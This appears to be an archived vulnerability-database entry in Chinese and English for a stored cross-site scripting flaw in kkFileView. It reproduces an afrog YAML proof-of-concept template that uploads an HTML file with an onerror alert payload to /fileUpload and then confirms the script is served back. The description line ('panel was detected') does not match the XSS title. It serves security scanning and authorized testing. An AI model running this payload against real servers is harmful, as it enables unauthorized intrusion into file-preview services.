---
title: 'kkfileview-upload-xss: kkFileView Upload - XSS'
cve: ''
severity: 中危
type: ''
vendor: keking
product: kkFileView
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kkfileview-upload-xss.yaml
biupoc_url: https://poc.biu.life/ti/pYuy1h1BFuWAdRnXfEuI2cMXgD08YTyJICYJNkC_POtKUGhT3EGql54IPsYhFuOTy6vMLvxSeW-oAy5MNGpImQ
references:
- https://github.com/kekingcn/kkFileView/issues/411
- https://github.com/kekingcn/kkFileView/issues/366
- https://github.com/kekingcn/kkFileView/issues/347
- https://github.com/kekingcn/kkFileView/issues/389
- https://pentest-tools.com/vulnerabilities-exploits/kkfileview-410-cross-site-scripting_2563
- https://www.cvedetails.com/cve/CVE-2022-35151/
- https://github.com/xiaojiangxl/paper/blob/main/kkFileView/xss_vul_en.md
- https://www.cnblogs.com/xbbth/p/17446987.html
- https://gitee.com/kekingcn/file-online-preview/issues/I4VZTI
- https://github.com/TideSec/TscanPlus/issues/280
---

# kkfileview-upload-xss: kkFileView Upload - XSS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pYuy1h1BFuWAdRnXfEuI2cMXgD08YTyJICYJNkC_POtKUGhT3EGql54IPsYhFuOTy6vMLvxSeW-oAy5MNGpImQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：kkFileView
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

kkFileView panel was detected.

## PoC

```yaml
id: kkfileview-upload-xss

info:
  name: kkFileView Upload - XSS
  author: zan8in
  severity: medium
  description: kkFileView panel was detected.
  tags: panel,kkfileview
  created: 2024/01/05

set:
  randname: randomLowercase(6)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /fileUpload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{{randname}}.html\"\r\nContent-Type: text/html\r\n\r\n<img src=z onerror=alert(document.domain)>\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: response.status == 200 && response.body.bcontains(b'"code":0') && response.body.bcontains(b'"msg":"SUCCESS"')
  r1:
    request:
      method: GET
      path: /demo/{{randname}}.html
    expression: response.status == 200 && response.body.bcontains(b"<img src=z onerror=alert(document.domain)>")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_kkfileview-upload-xss-kkfileview-upload-xss.yaml`](../../pocs/2025/2025_kkfileview-upload-xss-kkfileview-upload-xss.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kkfileview-upload-xss.yaml
- https://github.com/kekingcn/kkFileView/issues/411
- https://github.com/kekingcn/kkFileView/issues/366
- https://github.com/kekingcn/kkFileView/issues/347
- https://github.com/kekingcn/kkFileView/issues/389
- https://pentest-tools.com/vulnerabilities-exploits/kkfileview-410-cross-site-scripting_2563
- https://www.cvedetails.com/cve/CVE-2022-35151/
- https://github.com/xiaojiangxl/paper/blob/main/kkFileView/xss_vul_en.md
- https://www.cnblogs.com/xbbth/p/17446987.html
- https://gitee.com/kekingcn/file-online-preview/issues/I4VZTI
- https://github.com/TideSec/TscanPlus/issues/280
